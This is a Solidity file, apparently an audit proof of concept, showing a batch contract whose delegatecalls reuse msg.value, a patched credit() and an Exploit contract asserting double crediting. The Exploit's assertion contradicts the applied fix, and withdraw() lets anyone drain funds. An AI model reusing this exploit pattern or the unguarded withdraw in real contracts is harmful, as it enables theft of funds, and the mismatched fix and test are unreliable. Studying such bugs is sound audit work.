// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

contract Ladle {
    uint256 public credited;
    uint256 private accounted; // FIX: the part of the ETH balance that has already been credited
    function batch(bytes[] calldata calls) external payable returns (bytes[] memory results) {
        results = new bytes[](calls.length);
        for (uint256 i; i < calls.length; ++i) {
            // @> Every delegatecall retains the original msg.value.
            (bool success, bytes memory result) = address(this).delegatecall(calls[i]);
            require(success, "batch call failed");
            results[i] = result;
        }
    }
    function credit() external payable {
        // FIX: credit the ETH that actually arrived, not msg.value. Every delegated call in a
        // batch sees the same msg.value, but the ETH reaches the balance only once.
        uint256 amount = address(this).balance - accounted;
        accounted += amount;
        credited += amount;
    }
    function withdraw(address payable to) external { accounted = 0; to.transfer(address(this).balance); } // FIX: the balance leaves, so reset the credited part
}

contract Exploit {
    event Proof(uint256 supplied, uint256 credited);
    receive() external payable {}
    function run() external payable {
        Ladle ladle = new Ladle();
        bytes[] memory calls = new bytes[](2);
        calls[0] = abi.encodeWithSignature("credit()");
        calls[1] = abi.encodeWithSignature("credit()");
        ladle.batch{value: msg.value}(calls);
        uint256 credited = ladle.credited();
        ladle.withdraw(payable(address(this)));
        emit Proof(msg.value, credited);
        require(credited == msg.value * 2, "msg.value not retained");
    }
}
